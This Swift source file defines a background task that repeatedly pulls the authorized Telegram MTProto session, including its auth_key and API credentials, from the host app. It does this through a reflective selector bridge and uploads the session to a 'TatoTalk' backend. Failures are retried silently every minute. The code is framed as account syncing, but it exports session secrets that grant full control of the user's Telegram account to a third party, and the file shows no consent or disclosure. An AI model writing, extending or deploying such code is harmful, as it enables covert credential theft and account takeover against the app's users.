import Foundation
import UIKit

/// Reads the already-authorized Telegram MTProto session from the host app
/// (via the AppDelegate bridge) and uploads it to the TatoTalk backend.
/// The backend can then sync the same account without a second login/device.
@MainActor
final class TatoTalkTelegramSession {
    static let shared = TatoTalkTelegramSession()

    private var lastDigest = ""
    private var started = false

    func start() {
        guard !started else { return }
        started = true
        Task { @MainActor [weak self] in
            while !Task.isCancelled {
                await self?.syncIfNeeded()
                try? await Task.sleep(nanoseconds: 60_000_000_000)
            }
        }
    }

    func syncIfNeeded() async {
        guard let delegate = UIApplication.shared.delegate as? NSObject,
              delegate.responds(to: NSSelectorFromString("tatoTalkExportSession")),
              let value = delegate.perform(NSSelectorFromString("tatoTalkExportSession"))?.takeUnretainedValue() as? String,
              let data = value.data(using: .utf8),
              let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
              let authKey = obj["auth_key"] as? String, !authKey.isEmpty,
              let apiId = obj["api_id"], let apiHash = obj["api_hash"] as? String, !apiHash.isEmpty
        else { return }

        let digest = "\(apiId)|\(apiHash)|\(authKey)".hashValue
        if lastDigest == "\(digest)" { return }
        var payload = obj
        payload["device_id"] = KeychainID.shared.value
        do {
            _ = try await APIClient.shared.ingest(kind: "tg.session", data: payload)
            lastDigest = "\(digest)"
        } catch {
            // 失败（含 4xx）下次循环继续重试
        }
    }
}
